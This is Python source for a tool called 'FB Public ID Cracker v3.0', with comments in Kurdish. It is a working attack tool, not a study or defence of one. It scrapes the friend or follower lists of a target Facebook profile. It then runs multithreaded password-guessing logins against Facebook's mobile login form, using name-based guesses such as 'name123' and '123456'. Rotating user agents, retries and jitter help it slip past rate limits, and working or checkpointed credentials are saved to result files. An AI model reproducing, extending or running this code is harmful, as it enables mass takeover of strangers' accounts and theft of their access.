#!/usr/bin/env python3
# -*- coding: utf-8 -*-
#########################################
# Coded By HunterSl4d3
# A Product Of ToxicNoob
# https://github.com/Toxic-Noob/
# Hardened rewrite: v3.0
#########################################

"""
FB Public ID Cracker v3.0

گۆڕانکارییە سەرەکییەکان بەراورد بە v2.4:
  - session ی جێگیر + retry/backoff ی ئۆتۆماتیک
  - پاژینەیشنی تەواوی Graph API (پێشتر تەنها ٢٥ / ٥٠٠٠ ئەهات)
  - نووسینی ئەنجام بە thread-safe (append + lock، بێ race condition)
  - لیستی پاسوۆردی زۆر بەهێزتر (٢٢ کاندید بۆ هەر ئایدییەک)
  - dedupe، timeout، jitter، ئامارێژی کۆتایی، هەناردەی JSON
  - CLI ی تەواو (argparse) لەگەڵ مێنیوی ئینتەراکتیڤ
  - پشتگیری Windows / non-TTY (stty size لابرا)
"""

import argparse
import json
import os
import random
import re
import shutil
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime

import requests
from bs4 import BeautifulSoup
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

try:
    from lib.gen_token import *          # token_login / email_login / cookie_login
    HAS_GEN_TOKEN = True
except Exception:
    HAS_GEN_TOKEN = False

# ─────────────────────────── ڕێکخستن ───────────────────────────

TOKEN_FILE   = ".token"
RESULTS_DIR  = "results"
OK_FILE      = os.path.join(RESULTS_DIR, "ok.txt")
CP_FILE      = os.path.join(RESULTS_DIR, "cp.txt")
FAIL_FILE    = os.path.join(RESULTS_DIR, "fail.txt")

HOST         = "https://mbasic.facebook.com"
LOGIN_PAGE   = HOST + "/login/?next&ref=dbl&refid=8"
LOGIN_POST   = (HOST + "/login/device-based/regular/login/"
                "?refsrc=https%3A%2F%2Fmbasic.facebook.com%2F&lwv=100&refid=8")
GRAPH        = "https://graph.facebook.com"

TIMEOUT      = 20
MAX_RETRIES  = 3
JITTER       = 0.35
HIDDEN_FIELDS = {"lsd", "jazoest", "m_ts", "li", "try_number",
                 "unrecognized_tries", "login", "bi_xrwh", "__a"}

USER_AGENTS = [
    "Mozilla/5.0 (Linux; arm; Android 8.1.0; LM-Q610.FGN) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/81.0.4044.138 YaApp_Android/11.30 "
    "YaSearchBrowser/11.30 BroPP/1.0 SA/1 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 7.1.1; OPPO R11) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/83.0.4103.106 Safari/537.36 "
    "[FBAN/EMA;FBLC/id_ID;FBAV/239.0.0.10.109;]",
    "Mozilla/5.0 (Linux; Android 10; SM-A205U) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/88.0.4324.181 Mobile Safari/537.36",
]

BASE_HEADERS = {
    "origin": HOST,
    "referer": LOGIN_PAGE,
    "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "accept-language": "id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7",
    "accept-encoding": "gzip, deflate",
    "content-type": "application/x-www-form-urlencoded",
    "cache-control": "max-age=0",
    "upgrade-insecure-requests": "1",
}

# ─────────────────────────── ڕەنگ و چاپ ───────────────────────────

class C:
    G = "\033[92m"; R = "\033[91m"; Y = "\033[93m"
    B = "\033[94m"; M = "\033[95m"; D = "\033[90m"; X = "\033[0m"

NO_COLOR = False

def c_(txt, code):
    return txt if NO_COLOR else code + txt + C.X

def width():
    try:
        return shutil.get_terminal_size((80, 24)).columns
    except Exception:
        return 80

_FAST = False

def type_out(txt, delay=0.02):
    if NO_COLOR or _FAST:
        print(txt, flush=True)
        return
    for ch in txt + "\n":
        sys.stdout.write(ch)
        sys.stdout.flush()
        time.sleep(delay)

def say(txt):
    print(txt, flush=True)

def rule(char="*"):
    say(c_(char * width(), C.B))

# ─────────────────────────── ئامار ───────────────────────────

class Stats:
    def __init__(self):
        self.lock = threading.Lock()
        self.checked = 0
        self.ok = 0
        self.cp = 0
        self.fail = 0
        self.skipped = 0

    def bump(self, key, n=1):
        with self.lock:
            setattr(self, key, getattr(self, key) + n)

STATS = Stats()
_io_lock = threading.Lock()

# ─────────────────────────── سەشن ───────────────────────────

def make_session():
    s = requests.Session()
    retry = Retry(total=MAX_RETRIES, backoff_factor=0.7,
                  status_forcelist=(429, 500, 502, 503, 504),
                  allowed_methods=frozenset(["GET", "POST"]),
                  raise_on_status=False)
    s.mount("https://", HTTPAdapter(max_retries=retry, pool_maxsize=32))
    s.headers.update(BASE_HEADERS)
    s.headers["user-agent"] = random.choice(USER_AGENTS)
    return s

GRAPH_SESSION = make_session()

# ─────────────────────────── فایلەکان ───────────────────────────

def append_line(path, line):
    with _io_lock:
        with open(path, "a", encoding="utf-8") as f:
            f.write(line.rstrip() + "\n")

def ensure_dirs():
    os.makedirs(RESULTS_DIR, exist_ok=True)
    for p in (OK_FILE, CP_FILE, FAIL_FILE):
        open(p, "a", encoding="utf-8").close()

# ─────────────────────────── تووکن ───────────────────────────

def load_token():
    if os.path.exists(TOKEN_FILE):
        return open(TOKEN_FILE, encoding="utf-8").read().strip()
    return None

def save_token(token):
    with open(TOKEN_FILE, "w", encoding="utf-8") as f:
        f.write(token)

def validate_token(token):
    try:
        r = GRAPH_SESSION.get(
            GRAPH + "/me",
            params={"fields": "id,name,birthday", "access_token": token},
            timeout=TIMEOUT)
        js = r.json()
        if "error" in js:
            return None
        return js
    except Exception:
        return None

# ─────────────────────────── لۆگین ───────────────────────────

ME = {}

def login():
    token = load_token()
    if not token:
        login_menu()
        token = load_token()

    info = validate_token(token)
    if not info:
        logo()
        say(c_("\n    [!] Token بەسەرچووە یان ئایدییەکە لە Checkpoint دایە...", C.R))
        input(c_("\n    [*] Enter بکە بۆ گەڕانەوە بۆ مێنیوی لۆگین...", C.G))
        try:
            os.remove(TOKEN_FILE)
        except OSError:
            pass
        login_menu()
        return login()

    ME.update({
        "name": info.get("name", "?"),
        "id": info.get("id", "?"),
        "bd": info.get("birthday", "نەزانراو"),
        "token": token,
    })

def user_data():
    say(c_("*" * width(), C.Y))
    say(c_("\t[*] User Name : ", C.G) + ME["name"])
    say(c_("\t[*] BirthDay  : ", C.G) + str(ME["bd"]))
    say(c_("\t[*] User ID   : ", C.G) + ME["id"])
    say(c_("*" * width(), C.Y))

# ─────────────────────────── Graph API ───────────────────────────

class GraphError(Exception):
    def __init__(self, msg, code=None):
        super().__init__(msg)
        self.code = code

def graph_get(path, params=None):
    r = GRAPH_SESSION.get(GRAPH + path, params=params, timeout=TIMEOUT)
    try:
        js = r.json()
    except ValueError:
        raise GraphError("Graph API وەڵامی نادروستی دایەوە")
    if "error" in js:
        err = js["error"]
        raise GraphError(err.get("message", "نەزانراو"), err.get("code"))
    return js

def graph_iter(path, params=None, limit=None):
    """پاژینەیشنی تەواو بە شوێنکەوتنی paging.next."""
    n = 0
    params = dict(params or {})
    params["access_token"] = ME["token"]
    next_url, next_params = GRAPH + path, params
    while next_url:
        js = graph_get(next_url.replace(GRAPH, "", 1), next_params)
        for item in js.get("data", []):
            yield item
            n += 1
            if limit and n >= limit:
                return
        nxt = (js.get("paging") or {}).get("next")
        if not nxt:
            return
        next_url = nxt
        next_params = None   # next پێشتر تووکنی تێدایە

# ─────────────────────────── دروستکردنی پاسوۆرد ───────────────────────────

def name_tokens(full):
    out = []
    for part in re.split(r"\s+", (full or "").lower()):
        part = re.sub(r"[^a-z0-9]", "", part)
        if len(part) >= 3:
            out.append(part)
    return out

def pick_base(tokens):
    if not tokens:
        return None
    base = tokens[0]
    if base in ("md", "mohammad", "muhammad", "angel") or len(base) < 3:
        if len(tokens) > 1:
            base = tokens[1]
    return base

def build_passwords(base):
    b = base.lower()
    cap = b.capitalize()
    cands = [
        b + "12", b, b + "123", b + "1234", b + "12345", b + "123456",
        cap, cap + "12", cap + "123",
        b + "1", b + "01", b + "0", b + "007", b + "111", b + "321",
        b + "143", b + "@123", b + "_123", b + "123456789",
        b + "786", "123456", "123456789",
    ]
    seen, out = set(), []
    for p in cands:
        if p and p not in seen:
            seen.add(p)
            out.append(p)
    return out

# ─────────────────────────── هەوڵی لۆگین ───────────────────────────

def try_login(uid, pw):
    """ok | cp | bad | error"""
    for attempt in range(MAX_RETRIES):
        try:
            s = make_session()
            page = s.get(LOGIN_PAGE, timeout=TIMEOUT)
            soup = BeautifulSoup(page.text, "html.parser")

            data = {}
            for inp in soup.find_all("input"):
                n = inp.get("name")
                if n in HIDDEN_FIELDS:
                    data[n] = inp.get("value", "")

            data.update({
                "email": uid, "pass": pw,
                "prefill_contact_point": "", "prefill_source": "",
                "prefill_type": "", "first_prefill_source": "",
                "first_prefill_type": "", "had_cp_prefilled": "false",
                "had_password_prefilled": "false",
                "is_smart_lock": "false", "_fb_noscript": "true",
            })

            r = s.post(LOGIN_POST, data=data, timeout=TIMEOUT,
                       allow_redirects=True)
            cookies = s.cookies.get_dict()
            low = r.text.lower()

            if "c_user" in cookies:
                return "ok"
            if "checkpoint" in cookies:
                return "cp"
            if "<title>error</title>" in low:
                return "error"
            if "someting went wrong" in low or "something went wrong" in low:
                time.sleep(1.0 + attempt)
                continue
            return "bad"
        except requests.RequestException:
            time.sleep(1.5 * (attempt + 1))
    return "error"

def crack_worker(uid, full_name):
    if len(uid) < 14:
        STATS.bump("skipped")
        return

    tokens = name_tokens(full_name)
    base = pick_base(tokens)
    if not base:
        STATS.bump("skipped")
        return

    for pw in build_passwords(base):
        result = try_login(uid, pw)

        if result == "ok":
            STATS.bump("ok")
            append_line(OK_FILE, f"{uid} | {pw} | {full_name}")
            say(c_("[ Toxic-OK ] : ", C.G) + f"{uid}  |  {pw}")
            return
        if result == "cp":
            STATS.bump("cp")
            append_line(CP_FILE, f"{uid} | {pw} | {full_name}")
            say(c_("[ Toxic-CP ] : ", C.R) + f"{uid}  |  {pw}")
            return
        if result == "error":
            break

        time.sleep(JITTER + random.random() * JITTER)

    STATS.bump("fail")
    append_line(FAIL_FILE, f"{uid} | - | {full_name}")

# ─────────────────────────── کۆکردنەوەی ئامانج ───────────────────────────

def fetch_target(uid, limit):
    js = graph_get(f"/{uid}", {"access_token": ME["token"]})
    return js.get("name", "?")

def collect(mode, uid, limit):
    name = fetch_target(uid, limit)
    say(c_("\n    [*] User Name : ", C.G) + name)

    path = f"/{uid}/friends" if mode == "friends" else f"/{uid}/subscribers"
    params = {"limit": 100}

    targets, seen = [], set()
    try:
        for item in graph_iter(path, params, limit):
            i = str(item.get("id", "")).strip()
            if not i or i in seen:
                continue
            seen.add(i)
            targets.append((i, item.get("name", "")))
    except GraphError as e:
        msg = str(e).lower()
        if "permission" in msg:
            say(c_("\n    [!] کڵۆنکردنی لیست ئێستا بەردەست نییە (هەڵەی API).", C.R))
        elif "public" in msg or "unsupported" in msg:
            say(c_("\n    [!] لیستی ئەم بەکارهێنەرە کراوە نییە!", C.R))
        else:
            say(c_(f"\n    [!] هەڵە: {e}", C.R))
        return None, []
    return name, targets

# ─────────────────────────── مێنیوەکان ───────────────────────────

def logo():
    os.system("cls" if os.name == "nt" else "clear")
    banner = (
        "  ____                _    _____ ____  \n"
        " / ___|_ __ __ _  ___| | _|  ___| __ ) \n"
        "| |   | '__/ _` |/ __| |/ / |_  |  _ \\ \n"
        "| |___| | | (_| | (__|   <|  _| | |_) |\n"
        " \\____|_|  \\__,_|\\___|_|\\_\\_|   |____/ \n"
    )
    type_out(c_(banner, C.G), 0.008)
    type_out(c_("                A Product Of ToxicNoob", C.D), 0.01)
    time.sleep(0.4)
    rule()
    say(c_(" Author   : ", C.M) + "ToxicNoob")
    say(c_(" Tool     : ", C.M) + "FB Public ID Cracker")
    say(c_(" Version  : ", C.M) + "3.0")
    say(c_(" GitHub   : ", C.M) + "https://www.github.com/Toxic-Noob/")
    say(c_(" Coded By : ", C.M) + "HunterSl4d3")
    rule()

def crack_menu():
    login()
    logo()
    user_data()
    say(c_("\n    [*] Choose Your Option:", C.G))
    say("    [01] Public FriendList Cloning")
    say("    [02] Public Followers Cloning")
    say("    [03] Logout (Remove Token)")
    say("    [04] Exit")
    op = input(c_("\n    [*] Enter Your Option:> ", C.G)).strip().lstrip("0") or "0"

    while op not in ("1", "2", "3", "4"):
        say(c_("\n    [!] Choose a Correct Option!", C.R))
        op = input(c_("    [*] Enter Your Choice:> ", C.G)).strip().lstrip("0") or "0"

    if op == "1":
        run_interactive("friends")
    elif op == "2":
        run_interactive("followers")
    elif op == "3":
        logout()
    else:
        sys.exit(c_("\n    [*] Thanks For Using Our Tool!!\n", C.G))

def run_interactive(mode):
    uid = input(c_("\n    [*] Enter Public ID:> ", C.G)).strip()
    limit = ask_limit()
    process(mode, uid, limit)
    input(c_("\n    [*] Enter بکە بۆ گەڕانەوە...", C.G))
    crack_menu()

def ask_limit():
    raw = input(c_("    [*] Limit (Enter = بێ سنوور):> ", C.G)).strip()
    return int(raw) if raw.isdigit() else None

def login_menu():
    logo()
    say(c_("\n    [*] Choose Your Login Method: ", C.G))
    say("    [01] Login With Token")
    say("    [02] Login With User Pass" + ("" if HAS_GEN_TOKEN else c_("  (lib/gen_token پێویستە)", C.D)))
    say("    [03] Login With Cookie" + ("" if HAS_GEN_TOKEN else c_("  (lib/gen_token پێویستە)", C.D)))
    say("    [04] Exit")
    op = input(c_("\n    [*] Enter Your Choice:> ", C.G)).strip().lstrip("0") or "0"

    while op not in ("1", "2", "3", "4"):
        say(c_("\n    [!] Choose a Correct Option!", C.R))
        op = input(c_("    [*] Enter Your Choice:> ", C.G)).strip().lstrip("0") or "0"

    if op == "1":
        token_login()
    elif op == "2":
        if not HAS_GEN_TOKEN:
            say(c_("\n    [!] lib/gen_token.py نەدۆزرایەوە.", C.R)); return login_menu()
        email_login()
    elif op == "3":
        if not HAS_GEN_TOKEN:
            say(c_("\n    [!] lib/gen_token.py نەدۆزرایەوە.", C.R)); return login_menu()
        cookie_login()
    else:
        sys.exit(c_("\n    [*] Thanks For Using Our Tool!!\n", C.G))

def token_login():
    token = input(c_("\n    [*] Paste Your Token:> ", C.G)).strip()
    info = validate_token(token)
    if not info:
        say(c_("\n    [!] Token نادروستە!", C.R))
        input(c_("\n    [*] Enter بۆ هەوڵدانەوە...", C.G))
        return login_menu()
    save_token(token)
    say(c_("\n    [*] Logged In As: ", C.G) + info.get("name", "?"))
    time.sleep(0.8)
    crack_menu()

def logout():
    type_out(c_("\n    [*] Please Wait, Logging Out...", C.G))
    try:
        os.remove(TOKEN_FILE)
    except OSError:
        pass
    type_out(c_("    [*] Logged Out Successfully...", C.G))
    input(c_("\n    [*] Enter بۆ گەڕانەوە...", C.G))
    login_menu()

# ─────────────────────────── پرۆسێس ───────────────────────────

def process(mode, uid, limit, threads=20, json_out=None):
    name, targets = collect(mode, uid, limit)
    if targets is None:
        return

    if not targets:
        say(c_("\n    [!] هیچ ئایدییەک نەدۆزرایەوە.", C.R))
        return

    say(c_(f"\n    [*] Target : {name}"))
    say(c_(f"    [*] Total  : {len(targets)}"))
    rule()
    type_out(c_("    [*] Cracking Process Started...", C.G), 0.01)

    started = time.time()
    with ThreadPoolExecutor(max_workers=threads) as pool:
        futures = [pool.submit(crack_worker, u, n) for u, n in targets]
        for f in as_completed(futures):
            try:
                f.result()
            except Exception as e:
                say(c_(f"    [!] Worker error: {e}", C.R))

    elapsed = time.time() - started
    rule()
    say(c_(f"\n    [*] Done in {elapsed:.1f}s — "
           f"OK:{STATS.ok}  CP:{STATS.cp}  Fail:{STATS.fail}  Skip:{STATS.skipped}", C.Y))
    say(c_(f"    [*] Saved to {RESULTS_DIR}/", C.G))

    if json_out:
        with open(json_out, "w", encoding="utf-8") as f:
            json.dump({"target": uid, "name": name,
                       "stats": STATS.__dict__ | {"lock": None},
                       "finished": datetime.now().isoformat()},
                      f, ensure_ascii=False, indent=2, default=str)
        say(c_(f"    [*] JSON report: {json_out}", C.G))

def load_uid_file(path):
    out = []
    with open(path, encoding="utf-8") as f:
        for line in f:
            parts = line.strip().split("|")
            if not parts or not parts[0].strip():
                continue
            uid = parts[0].strip()
            name = parts[1].strip() if len(parts) > 1 else ""
            out.append((uid, name))
    return out

def process_list(items, threads, json_out=None):
    rule()
    started = time.time()
    with ThreadPoolExecutor(max_workers=threads) as pool:
        futures = [pool.submit(crack_worker, u, n) for u, n in items]
        for f in as_completed(futures):
            try:
                f.result()
            except Exception as e:
                say(c_(f"    [!] Worker error: {e}", C.R))
    rule()
    say(c_(f"\n    [*] Done in {time.time()-started:.1f}s — "
           f"OK:{STATS.ok}  CP:{STATS.cp}  Fail:{STATS.fail}  Skip:{STATS.skipped}", C.Y))

# ─────────────────────────── CLI ───────────────────────────

def build_parser():
    p = argparse.ArgumentParser(
        prog="fb-cracker",
        description="FB Public ID Cracker v3.0")
    p.add_argument("--token", help="تووکن بەکاربهێنە (پاشەکەوت دەکرێت)")
    p.add_argument("--mode", choices=["friends", "followers"],
                   help="جۆری کڵۆنکردن")
    p.add_argument("--uid", help="ئایدی ئامانج")
    p.add_argument("--file", help="فایلی ئایدییەکان (uid|name بۆ هەر دێرێک)")
    p.add_argument("--limit", type=int, help="زۆرترین ژمارەی ئایدی")
    p.add_argument("--threads", type=int, default=20)
    p.add_argument("--json", dest="json_out", help="ڕاپۆرتی JSON")
    p.add_argument("--fast", action="store_true", help="بێ ئەنیمەیشن")
    p.add_argument("--no-color", action="store_true")
    return p

def main():
    global NO_COLOR, _FAST
    args = build_parser().parse_args()

    NO_COLOR = args.no_color or not sys.stdout.isatty()
    _FAST = args.fast

    ensure_dirs()

    if args.token:
        info = validate_token(args.token)
        if not info:
            sys.exit(c_("    [!] Token نادروستە.", C.R))
        save_token(args.token)

    if args.file:
        if not args.token and not load_token():
            sys.exit(c_("    [!] تووکن پێویستە بۆ --file (--token بەکاربهێنە).", C.R))
        ME.update({"token": load_token(), "name": "-", "id": "-", "bd": "-"})
        process_list(load_uid_file(args.file), args.threads, args.json_out)
        return

    if args.mode and args.uid:
        if not args.token and not load_token():
            sys.exit(c_("    [!] تووکن پێویستە (--token).", C.R))
        ME.update({"token": load_token(), "name": "-", "id": "-", "bd": "-"})
        process(args.mode, args.uid, args.limit, args.threads, args.json_out)
        return

    try:
        if not load_token():
            login_menu()
        crack_menu()
    except KeyboardInterrupt:
        sys.exit(c_("\n    [*] Interrupted.\n", C.Y))

if __name__ == "__main__":
    main()